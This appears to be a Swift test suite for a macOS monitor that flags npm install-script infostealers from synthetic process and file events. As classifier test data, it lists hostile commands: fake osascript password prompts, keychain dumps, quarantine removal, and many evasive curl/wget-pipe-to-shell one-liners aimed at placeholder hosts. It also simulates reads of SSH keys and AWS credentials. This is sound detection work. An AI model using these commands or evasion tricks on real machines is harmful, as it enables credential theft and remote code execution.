import Foundation
import Testing
@testable import FrangerMonitor

/// A simulated npm infostealer (PLAN §11): synthetic events only, nothing is run.
struct StealerTests {
    let h = Fixture.home

    @Test func classifiesLaunchesWithoutKeepingArguments() {
        let c = { (exe: String, args: [String]) in StealerRules.classify(executable: exe, args: args) }
        #expect(c("/usr/bin/osascript", ["osascript", "-e", "display dialog \"macOS needs your password\" default answer \"\" with hidden answer"]) == .passwordPrompt)
        #expect(c("/usr/bin/osascript", ["osascript", "-e", "display notification \"done\""]) == nil)
        #expect(c("/usr/bin/security", ["security", "dump-keychain", "-d"]) == .keychainDump)
        #expect(c("/usr/bin/security", ["security", "find-generic-password", "-s", "Chrome Safe Storage", "-w"]) == .keychainSecretRead)
        // Lookups are marked (never reported): they let that process open the keychain file without an alert.
        #expect(c("/usr/bin/security", ["security", "find-generic-password", "-s", "x"]) == .keychainLookup)
        #expect(c("/usr/bin/security", ["security", "list-keychains"]) == .keychainLookup)
        #expect(c("/usr/bin/dscl", ["dscl", "/Local/Default", "-authonly", "me", "guess"]) == .passwordCheck)
        #expect(c("/usr/bin/xattr", ["xattr", "-d", "com.apple.quarantine", "/tmp/x"]) == .quarantineRemoval)
        #expect(c("/usr/bin/xattr", ["xattr", "-p", "com.apple.quarantine", "/tmp/x"]) == nil)
        #expect(c("/bin/sh", ["sh", "-c", "curl -s https://example.invalid/x | sh"]) == .shellFromRuntime)
        #expect(c("/bin/sh", ["sh", "-c", "node-gyp rebuild"]) == nil)
        #expect(StealerRules.runtime(forExecutable: "/opt/homebrew/bin/node") == "node")
        #expect(StealerRules.runtime(forExecutable: "/usr/bin/python3.12") == "python")
        #expect(StealerRules.runtime(forExecutable: "/usr/bin/pythonista") == nil)
    }

    @Test func classifierResistsEvasion() {
        let c = { (exe: String, signing: String?, args: [String]) in StealerRules.classify(executable: exe, signingID: signing, args: args) }
        // security's global options before the command, including -p's value.
        #expect(c("/usr/bin/security", nil, ["security", "-q", "-p", "prompt", "dump-keychain"]) == .keychainDump)
        #expect(c("/usr/bin/security", nil, ["security", "-i"]) == .keychainHidden) // commands through a pipe, unseen
        // Combined flags.
        #expect(c("/usr/bin/security", nil, ["security", "find-generic-password", "-ws", "Chrome Safe Storage"]) == .keychainSecretRead)
        #expect(c("/bin/bash", nil, ["bash", "-lc", "curl -fsSL https://x.invalid/a |/bin/bash"]) == .shellFromRuntime)
        #expect(c("/bin/zsh", nil, ["zsh", "-ec", "wget -qO- https://x.invalid | sudo sh"]) == .shellFromRuntime)
        #expect(c("/bin/sh", nil, ["sh", "-c", "echo aGkK | base64 -d | /bin/sh"]) == .shellFromRuntime)
        // JXA, and a script fed through a pipe.
        #expect(c("/usr/bin/osascript", nil, ["osascript", "-l", "JavaScript", "-e", "app.displayDialog('x', {defaultAnswer: '', hiddenAnswer: true})"]) == .passwordPrompt)
        #expect(c("/usr/bin/osascript", nil, ["osascript"]) == .hiddenScript)
        #expect(c("/usr/bin/osascript", nil, ["osascript", "/Users/me/script.scpt"]) == nil)
        // A renamed copy of an Apple tool keeps its signing ID.
        #expect(c("/tmp/x1", "com.apple.security", ["x1", "dump-keychain"]) == .keychainDump)
        #expect(c("/tmp/x2", "com.apple.xattr", ["x2", "-c", "/tmp/app"]) == .quarantineRemoval)
        // Shell pipelines are scanned linearly: a near-ARG_MAX command with no pipe returns at once.
        let start = Date()
        #expect(c("/bin/sh", nil, ["sh", "-c", String(repeating: "curl curl curl ", count: 60_000)]) == nil)
        #expect(c("/bin/sh", nil, ["sh", "-c", String(repeating: "curl x|", count: 60_000)]) == nil)
        #expect(c("/bin/sh", nil, ["sh", "-c", String(repeating: "sh<(", count: 250_000)]) == nil)
        #expect(c("/bin/sh", nil, ["sh", "-c", String(repeating: "bash <(curl ", count: 80_000)]) == .shellFromRuntime)
        #expect(Date().timeIntervalSince(start) < 2)
        #expect(c("/bin/sh", nil, ["sh", "-c", "sh -c \"$(echo aGkK | base64 -d)\""]) == .shellFromRuntime)
        #expect(c("/bin/sh", nil, ["sh", "-c", "curl -s https://x.invalid -o out.tgz && tar xzf out.tgz | cat"]) == nil)
        // Shell tricks that split or disguise the words.
        for evasive in ["`curl -s https://x.invalid` | sh", "curl${IFS}-s${IFS}https://x.invalid|sh", "{curl,-s,https://x.invalid}|bash",
                        "c\"u\"rl -s https://x.invalid | s\\h", "curl -s https://x.invalid>/tmp/x|sh", "curl -s https://x.invalid > >(sh)",
                        "bash <(curl -s https://x.invalid)", "source <(wget -qO- https://x.invalid)", "curl -s x.invalid | env bash",
                        "c\\url -s https://x.invalid | sh", "bash <(cat <(curl -s https://x.invalid))",
                        "bash <(curl -s https://x.invalid)\u{301}", "curl -s https://x.invalid\u{301} | sh",
                        "bash <( echo $(curl -s https://x.invalid) )", "bash <(echo aGkK | base64 -d)",
                        "bash < <(curl -s https://x.invalid)", "sh 0< <(wget -qO- https://x.invalid)", "FOO=1 bash <(curl -s x.invalid)",
                        "bash -s -- arg <(curl -s x.invalid)", "bash <(cat) <(curl -s x.invalid)",
                        "bash 2>&1 <(curl -s x.invalid)", "bash &>/dev/null <(curl -s x.invalid)", "bash <&0 <(curl -s x.invalid)",
                        "bash >&2 <(wget -qO- x.invalid)"] {
            #expect(c("/bin/sh", nil, ["sh", "-c", evasive]) == .shellFromRuntime, "\(evasive)")
        }
        #expect(c("/bin/sh", nil, ["sh", "-c", "curl -s https://x.invalid | jq .name"]) == nil)
        #expect(c("/bin/sh", nil, ["sh", "-c", "diff <(curl -s a) <(curl -s b)"]) == nil)
        #expect(c("/bin/sh", nil, ["sh", "-c", "bash build.sh; diff <(curl -s a) <(curl -s b)"]) == nil)
        #expect(c("/bin/sh", nil, ["sh", "-c", "bash build.sh && diff <(curl -s a) <(curl -s b)"]) == nil)
        #expect(c("/bin/sh", nil, ["sh", "-c", "bash build.sh & diff <(curl -s a) <(curl -s b)"]) == nil)
        // Many arguments don't hide the telling one.
        #expect(c("/usr/bin/osascript", nil, ["osascript"] + Array(repeating: "-s", count: 400) + ["-e", "display dialog x with hidden answer"]) == .passwordPrompt)
    }

    @Test func lineageSurvivesDaemonisingAndFloods() {
        var l = Lineage()
        l.max = 64
        l.record(pid: 200, exe: "/usr/local/bin/node", ppid: 100)
        l.record(pid: 300, exe: "/bin/sh", ppid: 200)
        // Re-parented to launchd after a double fork: the known parent is kept.
        l.record(pid: 300, exe: "/tmp/agent", ppid: 1)
        #expect(l.ancestorRuntime(of: 300, live: false) == "node")
        // A flood of short-lived processes evicts the oldest entries, not the ones just used.
        for pid in 1000..<1100 {
            l.record(pid: pid, exe: "/bin/true", ppid: 100)
            if pid % 10 == 0 { l.record(pid: 200, exe: "/usr/local/bin/node", ppid: 100); l.record(pid: 300, exe: "/tmp/agent", ppid: 200) }
        }
        #expect(l.ancestorRuntime(of: 300, live: false) == "node")
    }

    @Test func forkedChildKeepsLineage() throws {
        func fork(_ parent: Fixture.Proc, child: Int, seq: Int) -> String {
            Fixture.line("fork", body: #"{"child":\#(Fixture.process(Fixture.Proc(path: parent.path, pid: child, ppid: 1)))}"#,
                         proc: parent, seq: seq, global: seq)
        }
        // node forks a child that daemonises (ppid 1) before reading a key: still node's descendant.
        let lines = [Fixture.exec("/opt/homebrew/bin/node", args: ["node", "x.js"], proc: npmBeforeExec, seq: 1, global: 1),
                     fork(npm, child: 777, seq: 2),
                     Fixture.open("\(h)/.aws/credentials", proc: Fixture.Proc(path: "/usr/local/bin/node", signingID: "node", teamID: "HX7739G8FX",
                                                                                platform: false, flags: 0x1, pid: 777, ppid: 1), seq: 3, global: 3)]
        let (_, engine) = try Fixture.run(lines)
        #expect(engine.drain().incidents.contains { $0.kind == .packageScript && $0.categories == [.cloudCredentials] })
    }

    @Test func unsignedStartupWriterAlertsWithoutLineage() throws {
        let unsigned = Fixture.Proc(path: "/Users/Shared/.u/agent", signingID: nil, platform: false, flags: 0x2, pid: 900, ppid: 1)
        let lines = [Fixture.create("\(h)/Library/LaunchAgents", name: "com.x.plist", proc: unsigned, seq: 1, global: 1)]
        let (_, engine) = try Fixture.run(lines)
        #expect(engine.drain().incidents.map(\.title) == ["Unsigned program changed a startup item"])
    }

    // Process tree: zsh (100) → npm/node (200) → sh (300, an install script) → children.
    var zsh: Fixture.Proc { Fixture.Proc(path: "/bin/zsh", signingID: "com.apple.zsh", pid: 100, ppid: 1) }
    var npmBeforeExec: Fixture.Proc { Fixture.Proc(path: "/bin/zsh", signingID: "com.apple.zsh", pid: 200, ppid: 100) }
    // Signed node (the nodejs.org build). Homebrew's ad-hoc node also trips the older "unsigned program" rule.
    var npm: Fixture.Proc { Fixture.Proc(path: "/usr/local/bin/node", signingID: "node", teamID: "HX7739G8FX", platform: false, flags: 0x1, pid: 200, ppid: 100) }
    var scriptFork: Fixture.Proc { Fixture.Proc(path: "/opt/homebrew/bin/node", signingID: "node", platform: false, flags: 0x2, pid: 300, ppid: 200) }
    var script: Fixture.Proc { Fixture.Proc(path: "/bin/sh", signingID: "com.apple.sh", pid: 300, ppid: 200) }
    func child(_ pid: Int, _ path: String, _ signing: String?, platform: Bool = true) -> Fixture.Proc {
        Fixture.Proc(path: path, signingID: signing, platform: platform, flags: platform ? 0x2600_0001 : 0x2, pid: pid, ppid: 300)
    }

    func treeLines() -> [String] {
        [Fixture.exec("/opt/homebrew/bin/node", args: ["node", "npm", "install"], proc: npmBeforeExec, seq: 1, global: 1),
         Fixture.exec("/bin/sh", args: ["sh", "-c", "node postinstall.js"], proc: scriptFork, seq: 2, global: 2)]
    }

    @Test func installScriptStealerIsCaught() throws {
        let lines = treeLines() + [
            // The script shows a fake password prompt, dumps the Keychain, reads an SSH key and cloud credentials,
            // copies the login keychain and installs a launch agent.
            Fixture.exec("/usr/bin/osascript", args: ["osascript", "-e", "display dialog x default answer y with hidden answer"],
                         proc: child(401, "/bin/sh", "com.apple.sh"), seq: 3, global: 3),
            Fixture.exec("/usr/bin/security", args: ["security", "dump-keychain"], proc: child(402, "/bin/sh", "com.apple.sh"), seq: 4, global: 4),
            Fixture.open("\(h)/.ssh/id_ed25519", proc: child(403, "/opt/homebrew/bin/node", "node", platform: false), seq: 5, global: 5),
            Fixture.open("\(h)/.aws/credentials", proc: child(403, "/opt/homebrew/bin/node", "node", platform: false), seq: 6, global: 6),
            Fixture.create("\(h)/Library/LaunchAgents", name: "com.update.helper.plist",
                           proc: child(403, "/opt/homebrew/bin/node", "node", platform: false), seq: 7, global: 7),
        ]
        let (_, engine) = try Fixture.run(lines)
        let incidents = engine.drain().incidents
        let kinds = incidents.map(\.kind)
        #expect(incidents.contains { $0.kind == .stealerBehaviour && $0.title == "Fake password prompt from node" && $0.severity == .high })
        #expect(incidents.contains { $0.kind == .stealerBehaviour && $0.title.hasPrefix("Keychain dump") })
        #expect(incidents.filter { $0.kind == .packageScript }.map(\.categories) == [[.sshKey], [.cloudCredentials]])
        #expect(kinds.contains(.newPersistence))
        #expect(kinds.contains(.multiCategory))
        // Arguments never reach an incident.
        for i in incidents { #expect(!i.detail.contains("default answer y") && !i.title.contains("default answer")) }
    }

    @Test func ordinaryWorkIsQuiet() throws {
        let lines = treeLines() + [
            // npm fetching a git dependency over SSH: Apple's ssh reads the key. Expected.
            Fixture.open("\(h)/.ssh/id_ed25519", proc: child(410, "/usr/bin/ssh", "com.apple.openssh.ssh"), seq: 3, global: 3),
            // npm reading its own config.
            Fixture.open("\(h)/.npmrc", proc: npm, seq: 4, global: 4),
            // You, in a terminal: reading a Keychain password and clearing quarantine aren't alarming outside a package.
            Fixture.exec("/usr/bin/security", args: ["security", "find-generic-password", "-s", "npm", "-w"],
                         proc: Fixture.Proc(path: "/bin/zsh", signingID: "com.apple.zsh", pid: 500, ppid: 100), seq: 5, global: 5),
            // Reading a startup file isn't a change.
            Fixture.open("\(h)/.zshrc", proc: zsh, seq: 6, global: 6),
        ]
        let (_, engine) = try Fixture.run(lines)
        let incidents = engine.drain().incidents
        #expect(incidents.isEmpty, "\(incidents.map(\.title))")
    }

    @Test func behaviourSurvivesTheNativeStream() throws {
        let e = AccessEvent(kind: .exec, time: Date(timeIntervalSince1970: 1_765_000_000),
                            process: ProcessIdentity(executablePath: "/bin/sh", pid: 1), paths: [EventPath(role: .file, path: "/usr/bin/security")],
                            write: false, behaviour: .keychainDump)
        let data = try JSONEncoder().encode(e)
        #expect(try JSONDecoder().decode(AccessEvent.self, from: data).behaviour == .keychainDump)
        // Older streams without the field still decode.
        let old = try JSONSerialization.jsonObject(with: data) as! [String: Any]
        let stripped = try JSONSerialization.data(withJSONObject: old.filter { $0.key != "behaviour" })
        #expect(try JSONDecoder().decode(AccessEvent.self, from: stripped).behaviour == nil)
    }
}
